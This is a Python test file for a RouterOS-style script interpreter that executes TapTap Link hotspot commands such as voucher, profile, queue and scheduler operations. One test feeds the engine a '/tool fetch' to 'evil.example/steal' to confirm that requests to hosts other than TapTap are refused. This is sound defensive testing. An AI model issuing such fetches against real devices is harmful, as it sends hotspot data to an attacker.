"""TapTap Link commands: the RouterOS scripts TapTap Network sends are run by EasyHotSpot's
script engine.  The scripts in fixtures/taptap_link_scripts.json were built with TapTap's own
code (bfoon/taptap core/agent.py: wrap, command_body, inventory_piece_script, send_function)."""
import json
from pathlib import Path
from unittest import mock

from django.test import TransactionTestCase

from apps.hotspot.models import MacRule, Member, Plan, Voucher
from apps.network.models import Network
from apps.taptap import link as tt
from apps.taptap.models import TapTapLink
from apps.taptap.ros.script import Interp, ScriptError, parse
from apps.taptap.models import RosApiUser

FIX = json.loads((Path(__file__).parent / "fixtures" / "taptap_link_scripts.json").read_text())
URL = FIX["url"]


class FakeResp:
    def __init__(self, code=200, text=""):
        self.status_code, self.text, self.ok = code, text, code < 400


class FakeTapTap:
    """Records what the box sends back, like TapTap's /api/agent/v1/{ack,inventory} endpoints."""

    def __init__(self):
        self.gets, self.posts = [], []

    def get(self, url, **kw):
        self.gets.append(url)
        return FakeResp()

    def post(self, url, data=None, **kw):
        self.posts.append((url, data.decode() if isinstance(data, bytes) else data))
        return FakeResp()

    def acks(self):
        out = {}
        for u in self.gets:
            m = tt.ACK_RE.search(u)
            if m:
                out.setdefault(m.group(1), []).append((m.group(3), u))
        return out


def rows(body):
    out = []
    for rec in body.lstrip("#").split("\x1e"):
        if rec:
            out.append(dict(f.split("=", 1) for f in rec.split("\x1f") if "=" in f))
    return out


class ScriptEngineTests(TransactionTestCase):
    def run_ros(self, src, fetch=None):
        it = Interp(RosApiUser(name="t", group="full"), fetch=fetch)
        return it, it.run(src)

    def test_language(self):
        it, r = self.run_ros(':local a 5; :local b ($a + 2); :local s "x$a"; :return ($s . "-" . $b)')
        self.assertEqual(r, "x5-7")
        _, r = self.run_ros(':local t (1h + [:totime "30m"]); :return [:tostr $t]')
        self.assertEqual(r, "1h30m")
        _, r = self.run_ros(':local out [:toarray ""]; :for i from=1 to=3 do={ :set ($out->[:len $out]) ($i * 2) }; :return $out')
        self.assertEqual(r, [2, 4, 6])
        _, r = self.run_ros(':local m {a=1; b="two"}; :local o ""; :foreach k,v in=$m do={ :set o ($o . $k . $v) }; :return $o')
        self.assertEqual(r, "a1btwo")
        _, r = self.run_ros(':local f do={ :return ($x . "!") }; :return [$f x="hi"]')
        self.assertEqual(r, "hi!")
        _, r = self.run_ros(':local r "no"; :do { :error "boom" } on-error={ :set r "caught" }; :return $r')
        self.assertEqual(r, "caught")
        _, r = self.run_ros(':return [:pick "abcdef" 1 3]')
        self.assertEqual(r, "bc")
        _, r = self.run_ros(':global g 3; :local p [:parse ":global g; :return ($g + 1)"]; :return [$p]')
        self.assertEqual(r, 4)
        _, r = self.run_ros(':if ([:typeof $nope] = "nothing" || 1 = 2) do={ :return "nothing" } else={ :return "x" }')
        self.assertEqual(r, "nothing")
        with self.assertRaises(ScriptError):
            self.run_ros(':error "stop"')
        with self.assertRaises(ScriptError):
            parse(':if (1 = 1) do={ :put "a" ')

    def test_menus_from_script(self):
        _, r = self.run_ros('/ip hotspot user add name="S1" profile="P1" limit-uptime=2h; '
                            ':local i [/ip hotspot user find name="S1"]; :return [/ip hotspot user get $i limit-uptime]')
        self.assertEqual(r.s, 7200)
        v = Voucher.objects.get(code="S1")
        self.assertEqual((v.plan.name, v.limit_uptime, v.source), ("P1", 7200, "taptap"))
        _, n = self.run_ros(':return [/ip hotspot user print count-only where profile="P1" and !disabled]')
        self.assertEqual(n, 1)
        self.run_ros('/ip/hotspot/user/set [find name="S1"] disabled=yes')
        self.assertEqual(Voucher.objects.get(code="S1").status, "disabled")
        with self.assertRaises(ScriptError):
            self.run_ros('/ip firewall filter add chain=input action=drop')

    def test_fetch_only_reaches_taptap(self):
        tap = FakeTapTap()
        link = TapTapLink.get()
        link.base_url = URL
        fetch = tt._fetcher(tap, link, {}, [])
        self.run_ros(f'/tool fetch url="{URL}/x" output=none', fetch=fetch)
        self.assertEqual(tap.gets, [f"{URL}/x"])
        with self.assertRaises(ScriptError):
            self.run_ros('/tool fetch url="https://evil.example/steal" output=none', fetch=fetch)


class LinkMixin:
    def setUp(self):
        Network.objects.get_or_create(name="Hotspot", defaults=dict(iface="br-hs", cidr="10.20.0.1/22", zone="hotspot",
                                                                    dhcp_start="10.20.0.10", dhcp_end="10.20.3.250"))
        self.link = TapTapLink.get()
        self.link.base_url = URL
        self.link.save()

    def send(self, name):
        case = FIX["cases"][name]
        tap = FakeTapTap()
        with mock.patch("apps.taptap.link._after") as after:
            handled = tt.handle_commands(tap, self.link, case["script"])
        self.assertEqual(handled, len(case["ids"]))
        return tap, case, after

    def assert_ok(self, name):
        tap, case, after = self.send(name)
        acks = tap.acks()
        for c in case["ids"]:
            got = [s for s, _ in acks.get(str(c), [])]
            self.assertIn("ok", got, f"{name}: command {c} was answered {got} ({self.link._script_error})")
        return tap, after



class TapTapLinkCommandTests(LinkMixin, TransactionTestCase):
    def test_full_voucher_lifecycle(self):
        self.assert_ok("voucher_batch")
        v = Voucher.objects.get(code="AB12CD")
        self.assertEqual((v.plan.name, v.limit_uptime, v.status), ("TT Day", 86400, "unused"))
        day = Plan.objects.get(name="TT Day")
        self.assertEqual((day.max_devices, day.up_kbps, day.down_kbps), (2, 2000, 6000))
        self.assertEqual(day.ros_extra.get("keepalive-timeout"), "2h")
        self.assertEqual(Voucher.objects.get(code="ZX98YT").status, "disabled")
        m = Member.objects.get(username="member1")                 # a TapTap member is a member on the box
        self.assertEqual((m.check_password("s3cret"), m.note), (True, "TapTap member"))
        self.assertFalse(Voucher.objects.filter(code="member1").exists())
        self.assertTrue(Voucher.objects.filter(code="UNL777", plan__name="taptap-unlimited-1").exists())

        # the same batch again: existing users are updated in place, a refused code is reported by name
        Voucher.objects.filter(code="AB12CD").update(used_seconds=600, status="active")
        tap, _ = self.assert_ok("voucher_batch_again")
        part = [u for s, u in sum(tap.acks().values(), []) if s == "part"]
        self.assertEqual(len(part), 1)
        self.assertIn("THIS-CODE-IS-FAR-TOO-LONG", part[0])
        self.assertEqual(Voucher.objects.get(code="AB12CD").limit_uptime, 600 + 7200)

        self.assert_ok("extend")
        self.assertEqual(Voucher.objects.get(code="AB12CD").limit_uptime, 600 + 5 * 3600)
        self.assert_ok("extend_total")
        self.assertEqual(Voucher.objects.get(code="AB12CD").limit_uptime, 3600)
        self.assert_ok("disable")
        self.assertEqual(Voucher.objects.get(code="AB12CD").status, "disabled")
        self.assert_ok("enable")
        self.assertNotEqual(Voucher.objects.get(code="AB12CD").status, "disabled")
        self.assert_ok("expire")
        self.assertEqual(Voucher.objects.get(code="UNL777").status, "disabled")
        self.assert_ok("rename")
        self.assertFalse(Voucher.objects.filter(code="AB12CD").exists())
        self.assertEqual(Voucher.objects.get(code="NEW123").password or "NEW123", "NEW123")
        self.assert_ok("repass")
        self.assert_ok("limit")
        self.assertEqual(Voucher.objects.get(code="NEW123").limit_uptime, 3 * 3600)
        tap, case, _ = self.send("limit_missing")       # TapTap's verified write: a missing user is a failure
        self.assertEqual([s for s, _ in tap.acks()[str(case["ids"][0])]], ["fail"])
        self.assert_ok("heal")
        self.assert_ok("user_profile")
        week = Plan.objects.get(name="TT Week")
        self.assertEqual((week.max_devices, week.down_kbps), (3, 10000))
        self.assertEqual(Voucher.objects.get(code="NEW123").plan, week)
        self.assert_ok("profile_set")
        self.assertEqual(Plan.objects.get(name="TT Week").max_devices, 4)
        self.assert_ok("profile_shared")
        self.assertEqual(Plan.objects.get(name="TT Week").max_devices, 5)
        self.assert_ok("users_profile")
        self.assertEqual(Voucher.objects.get(code="NEW123").plan.name, "TT Month")
        self.assert_ok("mac_lock")
        self.assertEqual(Voucher.objects.get(code="NEW123").locked_mac, "aa:bb:cc:dd:ee:02")
        self.assert_ok("mac_unlock")
        self.assertEqual(Voucher.objects.get(code="NEW123").locked_mac, "")
        for name in ("unlock_all", "kick_mac", "disconnect", "ping", "sticky"):
            self.assert_ok(name)
        self.assert_ok("binding")
        self.assertTrue(MacRule.objects.filter(mac__iexact="aa:bb:cc:dd:ee:04").exists())
        self.assert_ok("binding_off")
        self.assert_ok("user_set")
        self.assertEqual(Voucher.objects.get(code="NEW123").status, "disabled")
        self.assert_ok("profile_remove")                 # still in use: kept, and that is not an error
        self.assertTrue(Plan.objects.filter(name="TT Month").exists())
        self.assert_ok("remove_one")                      # used or not, TapTap no longer sees it
        self.assertFalse(Voucher.objects.filter(code="NEW123", removed_at__isnull=True).exists())
        self.assert_ok("remove_many")
        self.assertFalse(Member.objects.filter(username="member1").exists())

    def test_inventory_upload(self):
        self.assert_ok("voucher_batch")
        tap, _ = self.assert_ok("inventory")
        by_cmd = {}
        for url, body in tap.posts:
            m = __import__("re").search(r"inventory\?c=(\d+)", url)
            by_cmd.setdefault(m.group(1), []).append((url, body))
        case = FIX["cases"]["inventory"]
        self.assertEqual(len(by_cmd), len(case["ids"]))       # every table uploaded (empty ones too)
        for url, body in sum(by_cmd.values(), []):
            self.assertIn("final=1", url) if url == by_cmd[url.split("c=")[1].split("&")[0]][-1][0] else None
            self.assertTrue(body.startswith("#"))
        users = rows(by_cmd[str(case["ids"][1])][-1][1])
        self.assertEqual({u["name"] for u in users}, {"AB12CD", "ZX98YT", "member1", "UNL777"})
        self.assertEqual(next(u for u in users if u["name"] == "AB12CD")["limit-uptime"], "1d")
        profiles = rows(by_cmd[str(case["ids"][0])][-1][1])
        self.assertIn("TT Day", {p["name"] for p in profiles})
        ident = rows(by_cmd[str(case["ids"][4])][-1][1])
        self.assertTrue(ident and ident[0].get("name"))

    def test_reboot_and_turbo(self):
        tap, after = self.assert_ok("reboot")
        self.assertIn("reboot", after.call_args[0][0])
        tap, case, after = self.send("turbo")
        self.assertIn("poll", after.call_args[0][0])

    def test_broken_script_is_answered_fail(self):
        script = FIX["cases"]["ping"]["script"].replace(":log info", ":log info [")   # unparsable command body
        tap = FakeTapTap()
        with mock.patch("apps.taptap.link._after"):
            tt.handle_commands(tap, self.link, script)
        self.assertEqual([s for s, _ in sum(tap.acks().values(), [])], ["fail"])


class QueueSchedulerApiTests(LinkMixin, TransactionTestCase):
    def test_speed_limits_reach_the_shaper(self):
        from apps.hotspot.models import Session
        from apps.taptap.ros.menus import queue_limit_for
        self.assert_ok("voucher_batch")
        v = Voucher.objects.get(code="AB12CD")
        s = Session.objects.create(voucher=v, ip="10.20.0.50", mac="aa:bb:cc:00:00:50", down_kbps=6000, up_kbps=2000)
        with mock.patch("agent.client.call") as call:
            self.assert_ok("limit_q")
        s.refresh_from_db()
        self.assertEqual((s.down_kbps, s.up_kbps), (4000, 1000))
        call.assert_any_call("hs_set_rate", ip="10.20.0.50", down_kbps=4000, up_kbps=1000)
        with mock.patch("agent.client.call"):
            self.assert_ok("unlimit_q")
        s.refresh_from_db()
        self.assertEqual((s.down_kbps, s.up_kbps), (6000, 2000))      # back to the plan speed
        with mock.patch("agent.client.call"):
            self.assert_ok("speed_q")
        self.assertEqual(queue_limit_for("10.20.0.51"), (2048, 512))   # applied at that client's next login

    def test_scheduler_runs_entries(self):
        from apps.taptap.tasks import ros_scheduler_tick
        it = Interp(RosApiUser(name="t", group="full"))
        it.run('/system script add name="hello" source=":log info \\"hi\\"; /ip hotspot user add name=\\"SCH1\\" profile=\\"P\\""; '
               '/system scheduler add name="every" interval=1m on-event="/system script run hello"')
        self.assertEqual(ros_scheduler_tick(), 1)
        self.assertTrue(Voucher.objects.filter(code="SCH1").exists())
        self.assertEqual(ros_scheduler_tick(), 0)                      # not due again for a minute

    def test_port_off_is_refused_honestly(self):
        from apps.taptap.ros.menus import Interfaces, Ctx
        port = Interfaces().rows(Ctx(None, "t"))[0]["name"]
        FIX["cases"]["port_off_real"] = dict(FIX["cases"]["port_off"],
                                             script=FIX["cases"]["port_off"]["script"].replace("ether5", port))
        tap, case, _ = self.send("port_off_real")
        self.assertEqual([s for s, _ in tap.acks()[str(case["ids"][0])]], ["fail"])
